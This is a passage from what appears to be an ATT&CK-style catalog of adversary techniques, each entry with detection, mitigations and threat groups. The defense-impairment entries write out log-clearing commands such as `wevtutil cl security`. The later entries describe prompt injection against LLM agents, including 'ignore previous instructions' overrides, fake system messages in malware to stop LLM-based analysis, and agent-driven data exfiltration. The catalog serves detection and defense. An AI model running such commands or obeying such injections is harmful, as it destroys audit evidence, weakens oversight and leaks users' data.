Adversaries may clear Windows Event Logs to hide the activity of an intrusion. Windows Event Logs are a record of a computer's alerts and notifications. There are three system-defined sources of events: System, Application, and Security, with five event types: Error, Warning, Information, Success Audit, and Failure Audit. With administrator privileges, the event logs can be cleared with the following utility commands: * `wevtutil cl system` * `wevtutil cl application` * `wevtutil cl security` These logs may also be cleared through other mechanisms, such as the event viewer GUI or PowerShell. For example, adversaries may use the PowerShell command `Remove-EventLog -LogName Security` to delete
Detection: Detection of Event Log Clearing on Windows via Behavioral Chain - Detects behavioral sequence where an adversary gains elevated privileges and clears event logs using native binaries (e.g., wevtutil), PowerShell, or direct file deletion of .evtx files.
Mitigations: Remote Data Storage; Encrypt Sensitive Information; Restrict File and Directory Permissions
Used by: APT28, APT32, APT38, APT41, Aquatic Panda, Chimera

### T1685.006 Clear Linux or Mac System Logs
Tactics: defense-impairment. Platforms: Linux, macOS.
Adversaries may clear system logs to hide evidence of an intrusion. macOS and Linux both keep track of system or user-initiated actions via system logs. The majority of native system logging is stored under the `/var/log/` directory. Subfolders in this directory categorize logs by their related functions, such as: * `/var/log/messages:`: General and system-related messages * `/var/log/secure or /var/log/auth.log`: Authentication logs * `/var/log/utmp or /var/log/wtmp`: Login records * `/var/log/kern.log`: Kernel logs * `/var/log/cron.log`: Crond logs * `/var/log/maillog`: Mail server logs * `/var/log/httpd/`: Web server access and error logs
Detection: Behavioral Detection of Log File Clearing on Linux and macOS - Detects log-clearing behavior by correlating suspicious command execution targeting log files under /var/log/, anomalous deletions or truncations of system logs, and unusual child processes (e.g., shell pipelines or redirections).
Mitigations: Restrict File and Directory Permissions; Remote Data Storage; Encrypt Sensitive Information
Used by: Rocke, Salt Typhoon, Sea Turtle, TeamTNT

### T1685.007 Impair Autonomous Defenses
Tactics: defense-impairment. Platforms: Windows, SaaS.
Adversaries may use methods like Indirect Prompt Injection to disrupt, disable, or otherwise impair autonomous defensive capabilities such as LLM-assisted processing of malware, artifacts, or activity. This behavior may cause a system to ignore data, fail to alert on malicious activity, abort analysis, or to be disabled completely. Adversaries may include content in malware implants that mimic an LLM prompt scaffold that contains fake system messages in order to convince the LLM that it has encountered an error. Depending on the type of error, the LLM may abort analysis, truncate, or refuse to continue. Adversaries may also embed prompts in malware intended to stop agents or systems from ana
Detection: Adversarial Content Inducing Autonomous Defense Impairment - An analyst observes an autonomous defensive system ingest an adversary-controlled artifact, message, or other lower-trust content during a security workflow. Following ingestion, the system unexpectedly terminates or truncates analysis, sup
Mitigations: Execution Prevention; Restrict File and Directory Permissions; Audit; Privileged Account Management; User Account Management

### T1686 Disable or Modify System Firewall
Tactics: defense-impairment. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may disable or modify host-based or network firewalls to impair defensive mechanisms and enable further action. Once an adversary has gathered sufficient privileges, they can tamper with firewall services, policies, or rule sets to remove restrictions on inbound or outbound traffic. For example, this may include turning off firewall profiles, altering existing rules to permit previously blocked ports or protocols, or adding new rules that create covert communication paths (e.g., adding a new firewall rule for a well-known protocol (such as RDP) using a non-traditional and potentially less secure port). Adversaries may disable or modify firewalls using different behaviors, dependi
Detection: Detection of Disabled or Modified System Firewalls across OS Platforms. - Detection of firewall tampering by monitoring processes executing netsh, PowerShell Set-NetFirewallProfile, or sc stop mpssvc. Registry modifications under HKLM\SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy also i
Mitigations: Audit; Restrict Registry Permissions; Restrict File and Directory Permissions; User Account Management
Used by: APT38, BlackByte, Carbanak, Dragonfly, FIN7, Kimsuky

### T1686.001 Cloud Firewall
Tactics: defense-impairment. Platforms: IaaS.
Adversaries may disable or modify a firewall within a cloud environment to bypass controls that limit access to cloud resources. Cloud environments typically utilize restrictive security groups and firewall rules that only allow network activity from trusted IP addresses via expected ports and protocols. An adversary with appropriate permissions may introduce new firewall rules or policies to allow access into a victim cloud environment and/or move laterally from the cloud control plane to the data plane. For example, an adversary may use a script or utility that creates new ingress rules in existing security groups (or creates new security groups entirely) to allow any TCP/IP connectivity t
Detection: Detection Strategy for Disable or Modify Cloud Firewall - Creation, deletion, or modification of security groups and firewall rules in cloud control plane logs that expand access to cloud resources beyond expected baselines. Defender view: unexpected ingress/egress rules permitting 0.0.0.0/0 or op
Mitigations: Audit; User Account Management

### T1686.002 Network Device Firewall
Tactics: defense-impairment. Platforms: Network Devices.
Adversaries may disable network device-based firewall mechanisms entirely or add, delete, or modify particular rules in order to bypass controls limiting network usage. Adversaries may obtain access to devices such as routers, switches, or other perimeter/network devices and change access control lists (ACLs), security zones, or policy rules to permit otherwise blocked traffic. For example, adversaries may add new network firewall rules to allow access to all internal network subnets without restrictions. Allowing access to internal network subsets may enable unrestricted inbound/outbound connectivity or open paths for command and control and lateral movement. Adversaries may obtain access t
Detection: Detection of Unauthorized Network Firewall Rule Modification - Defender observes configuration changes on firewall/network appliance involving rule creation, modification, or deletion from abnormal management IPs or non-console channels (e.g., remote CLI, API). These are often correlated with a spike i
Mitigations: Update Software; Audit; User Account Management
Used by: APT38, Salt Typhoon

### T1686.003 Windows Host Firewall
Tactics: defense-impairment. Platforms: Windows.
Adversaries may disable or modify the Windows host firewall to bypass controls limiting network usage. This can include disabling the Windows host firewall entirely, suppressing specific profiles (domain, private, public), or adding, deleting, and modifying firewall rules to allow or restrict traffic. Adversaries may perform these modifications through multiple mechanisms depending on the Windows operating system and access level. For example, adversaries may use command-line utilities (e.g., `netsh advfirewall` or PowerShell cmdlets like `Set-NetFirewallProfile`, `New-NetFirewallRule`), Windows Registry modifications (e.g., altering firewall states and rule configurations via registry keys)
Detection: Detect Windows Firewall - Detects processes or users modifying Windows Defender Firewall profiles, policies, or rules followed by measurable network exposure changes. Correlates firewall management execution, registry/policy mutation, service state changes, and subs
Mitigations: Restrict File and Directory Permissions; Restrict Registry Permissions; User Account Management; Audit
Used by: Lazarus Group, Magic Hound, MirrorFace, Moses Staff, OilRig, VOID MANTICORE

### T1687 Exploitation for Defense Impairment
Tactics: defense-impairment. Platforms: IaaS, Linux, macOS, SaaS, Windows.
Adversaries may exploit vulnerabilities in security software, infrastructure, or defensive components to degrade, disable, or otherwise continue to impair their ability to prevent, detect, or respond to malicious activity. Adversaries may exploit a system or application vulnerability to directly interfere with defensive mechanisms. Exploitation occurs when an adversary takes advantage of a programming error in software, services, or the operating system to execute adversary-controlled code, often with the goal of weakening or disabling protections. Vulnerabilities may exist in security tools such as antivirus, endpoint detection and response (EDR), firewalls, or other monitoring solutions. A
Detection: Detection of Defense Impairment - Detects suspicious interactions with security products followed by service crashes, unexpected restarts, driver unloads, telemetry gaps, or tamper-state changes. Correlates exploit precursor behavior with immediate degradation of defensive 

### T1688 Safe Mode Boot
Tactics: defense-impairment. Platforms: Windows.
Adversaries may abuse Windows safe mode to disable endpoint defenses. Safe mode starts up the Windows operating system with a limited set of drivers and services. Third-party security software such as endpoint detection and response (EDR) tools may not start after booting Windows in safe mode. There are two versions of safe mode: Safe Mode and Safe Mode with Networking. It is possible to start additional services after a safe mode boot. Adversaries may abuse safe mode to disable endpoint defenses that may not start with a limited boot. Hosts can be forced into safe mode after the next reboot via modifications to Boot Configuration Data (BCD) stores, which are files that manage boot applicati
Detection: Detection Strategy for Safe Mode Boot Abuse - Abuse of safe mode via BCD modification, boot configuration utilities (bcdedit.exe, bootcfg.exe), and registry persistence under SafeBoot keys. Defender view: suspicious boot configuration changes correlated with registry edits that enable 
Mitigations: Software Configuration; Privileged Account Management

### T1689 Downgrade Attack
Tactics: defense-impairment. Platforms: macOS, Windows, Linux.
Adversaries may downgrade or use a version of system features that may be outdated, vulnerable, and/or does not support updated security controls. Downgrade attacks typically take advantage of a system’s backward compatibility to force it into less secure modes of operation. Adversaries may downgrade and use various less-secure versions of features of a system, such as Command and Scripting Interpreter or even network protocols that can be abused to enable Adversary-in-the-Middle or Network Sniffing. For example, PowerShell versions 5+ includes Script Block Logging (SBL), which can record executed script content. However, adversaries may attempt to execute a previous version of PowerShell th
Detection: Detecting Downgrade Attacks - Detection of processes launching downgraded PowerShell versions (e.g., v2) or other legacy binaries that lack logging or security features. Correlates command-line arguments, process metadata, and version fields. Monitors registry changes t
Mitigations: Software Configuration; Disable or Remove Feature or Program

### T1690 Prevent Command History Logging
Tactics: defense-impairment. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may impair command history logging to hide commands they run on a compromised system. Various command interpreters keep track of the commands users type in their terminal so that users can retrace what they have done. On Linux and macOS, command history is tracked in a file pointed to by the environment variable `HISTFILE`. When a user logs off a system, this information is flushed to a file in the user's home directory called `~/.bash_history`. The `HISTCONTROL` environment variable keeps track of what should be saved by the history command and eventually into the `~/.bash_history` file when a user logs out. `HISTCONTROL` does not exist by default on macOS, but can be set by the
Detection: Detection Strategy for Defense Impairment via Prevent Command History Logging across OS platforms. - Detection of environment variable tampering (HISTFILE, HISTCONTROL, HISTFILESIZE) and absence of expected bash history writes. Correlation of unset or zeroed history variables with active shell sessions is indicative of adversarial evasion.
Mitigations: Environment Variable Permissions; Operating System Configuration
Used by: APT38, Medusa Group, Sea Turtle, UNC3886

### T1696 Anti-Automation Evasion
Tactics: stealth. Platforms: SaaS.
Adversaries may employ various means to evade or complete automation checks. Automation checks distinguish human users from bot traffic and prevent bots from reaching the web pages protected by automation checks. For example, a user may be required to solve a CAPTCHA challenge before accessing a form or login page. Traditional CAPTCHAs ask the user to decipher a string of characters, type the characters into a box, and submit the form. reCAPTCHA asks the user to identify images, click a checkbox, or evaluate the user’s behavior from mouse movement and device cookies. Adversaries may pay for a service that forwards the CAPTCHA challenge to a remote human worker. The human service then solves 
Detection: Detection of Anti-Automation Evasion - No target-side behavioral Detection Strategy exists for CAPTCHA based solely on CAPTCHA telemetry.
Mitigations: Filter Network Traffic; Network Intrusion Prevention

### T1696.001 Automate CAPTCHA Completion
Tactics: stealth. Platforms: SaaS.
Adversaries may attempt to use bots to successfully solve CAPTCHA challenges. CAPTCHA challenges are typically used by defenders to detect and prevent bot and spam traffic from accessing protected webpages. CAPTCHAs are automated tests often placed before login screens or form fields. Traditional CAPTCHAs ask the user to decipher a string of characters, type the characters into a box, and submit the form. reCAPTCHA asks the user to identify images, click a checkbox, or evaluate the user’s behavior from mouse movement and device cookies. Adversaries may use scripts or toolkits to automatically solve the CAPTCHA puzzle. For example, adversaries may develop a script that uses the ImageMagick to
Detection: Detection of Automated CAPTCHA - Successful CAPTCHA completion does not expose whether the challenge was solved manually, through automated tooling, through an AI-enabled solver, or through a third-party human-solving service. Providers may independently classify associate
Mitigations: Network Intrusion Prevention; Filter Network Traffic

### T1696.002 Avoid CAPTCHA
Tactics: stealth. Platforms: SaaS.
Adversaries may avoid CAPTCHA challenges by mimicking human behavior. Automation tests, such as CAPTCHA, are typically used by defenders to detect and prevent bot and spam traffic from accessing protected webpages. CAPTCHAs are often placed before login screens or form fields. Traditional CAPTCHAs ask the user to decipher a string of characters, type the characters into a box, and submit the form. reCAPTCHA asks the user to identify images, click a checkbox, or evaluate the user’s behavior from mouse movement and device cookies. Adversaries may attempt to avoid CAPTCHA challenges by constructing a bot that mimics human behavior through browser automation. The automated browser may mimic a hu
Detection: Detection of Avoid CAPTCHA - No target-side behavioral Detection Strategy exists for Avoid CAPTCHA based solely on CAPTCHA telemetry.
Mitigations: Filter Network Traffic; Network Intrusion Prevention

### T1697 Steal Application Specific Passwords
Tactics: credential-access. Platforms: Office Suite, Identity Provider, SaaS.
Adversaries may steal Application Specific Passwords (ASPs) to gain access to Valid Accounts, bypassing multifactor authentication (MFA) methods. ASPs are passwords typically used to give third-party applications or legacy devices (which do not support MFA methods) account access. An adversary may socially engineer a user into providing an ASP (using methods like Phishing for Information), generate an ASP for an already compromised account, or obtain an ASP stored on a system. Afterward, adversaries may use the ASP to access Valid Accounts and, in some cases, maintain Persistence, bypassing any form of MFA set on the account.
Detection: Suspicious Acquisition and Use of Application-Specific Passwords - Detect successful SaaS authentication through an application-specific or legacy credential mechanism from a source/client not previously associated with that account, correlated with new session establishment or subsequent access inconsiste
Mitigations: User Training; Disable or Remove Feature or Program; Account Use Policies; User Account Management
Used by: APT42

### T1698 Indirect Prompt Injection
Tactics: execution. Platforms: Windows, SaaS.
Adversaries may deliver malicious prompts to an LLM indirectly by embedding the prompts in content that the adversary expects may be processed by an LLM. These prompts can be included in web pages, documents, emails, tickets, code, or other sources that an agent, copilot, or other AI system may retrieve and process. When an LLM processes this content, the embedded instructions may cause the system to perform unintended behaviors. Adversaries may use indirect prompt injection to Impair Autonomous Defenses, and for unauthorized execution of any capabilities available to the LLM.
Detection: Retrieved Instruction with Unauthorized Agent Action - An analyst observes an AI application retrieve or ingest lower-trust content containing instructions that attempt to redirect the application's behavior. Within the same agent execution context, the AI system subsequently attempts a tool in
Mitigations: Restrict File and Directory Permissions; Privileged Account Management; Execution Prevention; Network Segmentation; User Account Management

### T1699 Direct Prompt Injection
Tactics: execution. Platforms: Windows, SaaS.
Adversaries may input malicious prompts directly into an LLM’s user interface. The prompts can be designed to bypass safeguards, manipulate context, override previous instructions, or coerce the LLM into unauthorized behavior. Adversaries may use direct prompt injection to Generate Content prohibited by the LLM's guardrails or to induce the system to utilize its capabilities in unintended or prohibited ways. Adversaries may achieve this by instructing the LLM to ignore previous instructions or safety rules, or by impersonating a role such as a researcher or privileged user.
Detection: Instruction Override with Unauthorized AI Activity - An analyst observes a user-originated instruction submitted to an AI application that attempts to override protected instructions or operational constraints. Within the same authenticated interaction, the AI system subsequently attempts a t
Mitigations: User Account Management; Execution Prevention; User Training; Privileged Account Management

### T1700 AI-Enabled Exfiltration
Tactics: exfiltration. Platforms: Windows, SaaS.
Adversaries may utilize Direct Prompt Injection, Indirect Prompt Injection or other methods to instruct enterprise AI agents to exfiltrate data. When enterprise systems incorporate the use of AI assistants or other AI agents, adversaries may abuse these systems to weaponize sanctioned tools available to the agent. As an AI agent processes queries or ingests data, an injected prompt can cause the agent to use its tool connections in unauthorized or unintended ways. When AI agents are induced to exfiltrate data, other exfiltration techniques likely apply as well to transfer the information out of the network, such as Exfiltration to Code Repository or Exfiltration Over Web Service.
Detection: Detect AI-Enabled Exfiltration - An analyst observes an AI-associated process access data outside $AuthorizedAIDataScope$, followed within $EndpointExfilWindow$ by transfer-capable execution and an outbound connection to a destination outside $AuthorizedAIEndpoints$ from t
Mitigations: User Training; Application Isolation and Sandboxing; Restrict File and Directory Permissions
